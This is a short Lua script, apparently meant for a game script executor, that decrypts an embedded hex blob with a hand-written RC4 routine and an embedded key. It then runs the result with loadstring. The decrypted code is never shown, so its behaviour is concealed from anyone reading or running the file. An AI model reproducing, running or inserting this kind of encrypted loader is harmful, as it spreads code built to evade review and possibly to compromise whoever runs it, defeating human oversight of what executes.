--[[ ⚓ El Capitan on top ]]
local k="228fd64eea8713d070401b016a2eb88cb7adc1479762eae7c3cabfdba0f75e65"
local d="87ce988bffff045014351376beef6947ad91db5a564eabc409df932727ca9e9ff3224fec9c8f019a6f8829b3fb33e06d3c44a7f6de23f4b982271a98c77093ea7f7bc01145352f6592c422a4012d80cc716000c62f78e1364b335a4cd2c998dcdf8aa4b58673efb991e190590e07c004d4ea3cdedb76e762a6669883c0f9357387b6eb4bf376f7223a57279a4f6380a59273c17c99924ec4ba977053faa07572a31fab67e20a511aca9e5670d247c1e42887c65053a410c35464b9d078b58095fe216bd753f39082eccd76bff60e308412a76d5aa7078c7e26cb58c9407ed4a465d3cbb447ce5b7b6a58de39869225edf23cee9d61a170975d2c1ec2d5d94f65c17e438ac9c6b6e674ad8adf31d9a1fdf2edd2cd185638d109053668a0e5cd01361b"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
